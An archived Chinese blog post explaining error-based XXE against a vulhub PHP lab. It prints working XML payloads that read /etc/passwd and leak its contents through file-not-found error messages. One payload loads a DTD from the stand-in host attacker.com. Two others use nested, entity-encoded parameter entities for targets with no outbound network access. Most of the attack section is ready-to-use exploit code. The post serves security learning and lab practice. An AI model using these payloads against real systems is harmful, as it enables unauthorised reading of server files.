---
title: Error Based XXE
author: curlysean
blog_name: CurlySean's Blog
blog_url: https://curlysean.github.io/
source_url: https://curlysean.github.io/2025/12/12/Error%20Based%20XXE
published_at: '2025-12-12'
archived_at: '2027-01-01'
category: 01-web-security
tags:
- trick
summary: 这里是 CurlySean 的个人技术博客，记录漏洞研究、代码审计与攻防实践，整理可以复现、验证与继续推演的技术细节。
license: 版权归原作者所有
content_hash: sha256:f17c8615ad95bf1ccb05540e544bf1f07fa2fb3e0a4639facddb67896c73288c
---

> **原文标题**：Error Based XXE
> **作者 / 博客**：curlysean（[CurlySean's Blog](https://curlysean.github.io/)）
> **原文链接**：<https://curlysean.github.io/2025/12/12/Error%20Based%20XXE>
> **发布日期**：2025-12-12 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

FIELD NOTE / 2025

[trick ↗](/categories/trick/)

ON THIS PAGE

本文没有分节目录。

发布2025.12.12

更新2025.12.12

阅读**约 1 分钟**

标签**1**

在看代码审计知识星球时，学到了一种新的XXE的利用方式：Error Based XXE，一般在无回显的情况下使用

先来说报错XXE的前提条件：目标服务器开启了报错（报错XXE当然要报错了）

漏洞环境：<https://github.com/vulhub/vulhub/tree/master/php/php_xxe>

首先贴出来Error Based XXE的Poc

```xml
<?xml version="1.0" ?>
<!DOCTYPE message [
<!ENTITY % ext SYSTEM "http://attacker.com/ext.dtd">
%ext;
]>
<message></message>
```

`ext.dtd`的内容如下，开启http服务将其暴露在公网

```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
```

看到上面的Poc，和我们无回显XXE的Poc非常相似，只是`http/ftp`协议被替换成了`file`协议，通过`FileNotFound`异常将我们读取到的内容回显出来，并且使用`file`协议并不会因为换行的原因无法读取多行文件

这种情况明显是在出网的情况下，而在不出网的情况下，也有解决办法

首先将`ext.dtd`引入进来，替换掉`%ext`，并且将其中的`%`进行Unicode编码

```xml
<?xml version="1.0" ?>
<!DOCTYPE message [
	<!ENTITY % file SYSTEM "file:///etc/passwd">
	<!ENTITY % eval "
		<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/&#x25;file;'
		>
	">
%eval;
%error;
]>
<message></message>
```

可以看到我们的路径已经爆出来了`<font style="color:rgb(0, 0, 0);">file:///nonexistent/%file</font>`，但是`<font style="color:rgb(0, 0, 0);">%file</font>`并没有被替换为`<font style="color:rgb(0, 0, 0);">/etc/passwd</font>`

![Error Based XXE](./images/01.webp)

我们只需要再嵌套再一个内部实体，就可以将`%file`替换为我们读取到的内容

```xml
<?xml version="1.0" ?>
<!DOCTYPE message [
    <!ENTITY % condition '
        <!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
        <!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">
        &#x25;eval;
        &#x25;error;
'>
    %condition;
]>
<message>any text</message>
```

![Error Based XXE](./images/02.webp)

[# trick](/tags/trick/)

[更新一篇
**EL表达式Trick**](/2025/12/18/EL%E8%A1%A8%E8%BE%BE%E5%BC%8FTrick/)
[更早一篇
**JavaScript大小写特性**](/2025/12/10/JavaScript%E5%A4%A7%E5%B0%8F%E5%86%99%E7%89%B9%E6%80%A7/)
